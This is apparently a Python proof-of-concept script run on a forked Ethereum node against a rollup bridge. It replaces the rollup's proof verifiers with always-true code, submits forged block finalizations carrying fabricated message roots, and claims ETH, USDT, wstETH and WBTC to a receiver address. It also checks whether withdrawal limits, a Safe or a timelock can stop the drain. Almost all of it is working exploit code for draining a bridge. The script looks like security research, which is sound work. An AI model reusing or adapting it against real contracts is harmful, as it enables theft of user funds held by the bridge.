import os; os.environ['FP']='8613'
from pqr import *
from d1 import node
L='0xd19d4b5d358258f05d7b411e21a1460d11b0876f'; TB='0x051f1d88f0af5763fb888ec4378b4d8b29ea3319'; V=['0x0b3943f4b1397c7a9f268d8b84f127a78c66414c','0x1d930e3fac9fbc7026ec17962d2f57d558d37532']; OP='0x52ff08f313a00a54e3beffb5c4a7f7446efb6754'; SAFE='0x892bb7eed71efb060ab90140e7825d8127991dd3'; TL='0xd6b95c960779c72b8c6752119849318e5d550574'
SH='(bytes32,bytes32,bytes32,bytes32,bytes32)'; FD=f'(bytes32,uint256,{SH},uint256,uint256,bytes32,bytes32,uint256,uint256,uint256,uint256,uint256,bytes32,bytes32[],address[],bytes)'
SG=f'finalizeBlocks(bytes,uint256,{FD})'; x=json.load(open('lin_tx.json'))['input']; assert cd(SG,(b'1',0,(b'\0'*32,0,(b'\0'*32,)*5,0,0,b'\0'*32,b'\0'*32,0,0,0,0,0,b'\0'*32,[],[],b'')))[:10]==x[:10],'sel'
pf,pt,d=decode(['bytes','uint256',FD],bytes.fromhex(x[10:])); print('last real finalization to L2 block',d[1])
RT='0x'+'c7'*20; M=2**61; bal=lambda a:int(f.rpc('eth_getBalance',[a,'latest']),16)
def msg(to,val,data,n,frm): 
    leaf=keccak(encode(['address','address','uint256','uint256','uint256','bytes'],[frm,to,0,val,n,data])); sib=[bytes(32)]*5; h=leaf
    for z in sib: h=keccak(h+z)
    return h,cd('claimMessageWithProof((bytes32[],uint256,uint32,address,address,uint256,uint256,address,bytes32,bytes))',((sib,n,0,frm,to,0,val,'0x'+'0'*40,h,data),))
def fin(roots,t=0,step=1,proof=pf):
    lb=int(f.sc(L,'currentL2BlockNumber()'),16); s=d[2]; e=(s[2],lb+step,s,d[4],d[4],d[6],d[6],d[8],d[8],5,d[11],d[11],bytes.fromhex(f.sc(L,'forcedTransactionRollingHashes(uint256)',(d[11],))[2:]),roots,[],b'')
    return why(f.tx(OP,L,cd(SG,(proof,t,e)),gas=20000000))
S=f.rpc('evm_snapshot',[])
try:
    B0=bal(L); lim=int(f.sc(L,'limitInWei()'),16); print('rollup ETH',B0/1e18,'limit',lim/1e18,'period s',int(f.sc(L,'periodInSeconds()'),16),'used',int(f.sc(L,'currentPeriodAmountInWei()'),16)/1e18)
    rs='0x'+f.sc(TB,'remoteSender()')[-40:]; print('remote bridge',rs)
    toks={'USDT':'0xdac17f958d2ee523a2206206994597c13d831ec7','wstETH':'0x7f39c581f595b53c5cb19bd0b3f8da6c935e2ca0','WBTC':'0x2260fac5e5542a773aa44fbcfedf7c193bc2c599'}
    ms=[msg(RT,10**22 if B0>10**22 else B0,b'',M,ME)]
    for i,(k,t) in enumerate(toks.items()): ms.append(msg(TB,0,bytes.fromhex(cd('completeBridging(address,uint256,address,uint256,bytes)',(t,b2:=B(t,TB),RT,1,b''))[2:]),M+1+i,rs)); print(k,'held',b2)
    ms.append(msg(RT,min(10**22,B0-10**22),b'',M+9,ME)); R=[m[0] for m in ms]
    print('real verifier, replayed proof',fin(R)[:60],'| not operator',why(f.tx(ANY,L,cd(SG,(pf,0,d)),gas=20000000))[:90])
    for v in V: f.rpc('anvil_setCode',[v,'0x600160005260206000f3'])
    s1=f.rpc('evm_snapshot',[])
    def claims(who=ANY): 
        for n,m in zip(['ETH 10,000','USDT','wstETH','WBTC'],ms): print('   claim',n,why(f.tx(who,L,m[1],gas=3000000))[:110])
        print('   receiver ETH',bal(RT)/1e18,[ (k,B(t,RT)) for k,t in toks.items()])
    print('BEFORE forged, type 0:',fin(R)); claims(); print('   more ETH same day',why(f.tx(ANY,L,ms[4][1]))[:100]); warp(86401*int(1)); print('   next day',why(f.tx(ANY,L,ms[4][1]))[:100],bal(RT)/1e18)
    f.rpc('evm_revert',[s1]); s1=f.rpc('evm_snapshot',[]); print('type 1:',fin(R,1)); f.rpc('evm_revert',[s1]); s1=f.rpc('evm_snapshot',[])
    U=lambda i:cd('unsetVerifierAddress(uint256)',(i,)); print('stranger unset',why(f.tx(ANY,L,U(0)))[:60]); print('SETTING Safe unsets type 0',why(f.tx(SAFE,L,U(0)))); print('  forged type 0',fin(R)[:80],'| type 1',fin(R,1)[:80]); print('  unsets type 1',why(f.tx(SAFE,L,U(1)))); print('  forged',fin(R)[:80],fin(R,1)[:80]); f.rpc('evm_revert',[s1]); s1=f.rpc('evm_snapshot',[])
    print('forged first',fin(R)); [f.tx(SAFE,L,U(i)) for i in (0,1)]; print('then both unset; claims on the root already recorded:'); claims()
    f.rpc('evm_revert',[s1]); s1=f.rpc('evm_snapshot',[]); Z=dep('0x69600060005260206000f3600052600a6016f3'); print('reject contract',f.rpc('eth_getCode',[Z,'latest'])); st=lambda i:cd('setVerifierAddress(address,uint256)',(Z,i)); print('Safe directly',why(f.tx(SAFE,L,st(0)))[:70],'| timelock',[why(f.tx(TL,L,st(i))) for i in (0,1)],'minDelay',f.sc(TL,'getMinDelay()')); print('  forged',fin(R)[:80],fin(R,1)[:80])
finally: print('back',f.rpc('evm_revert',[S]))
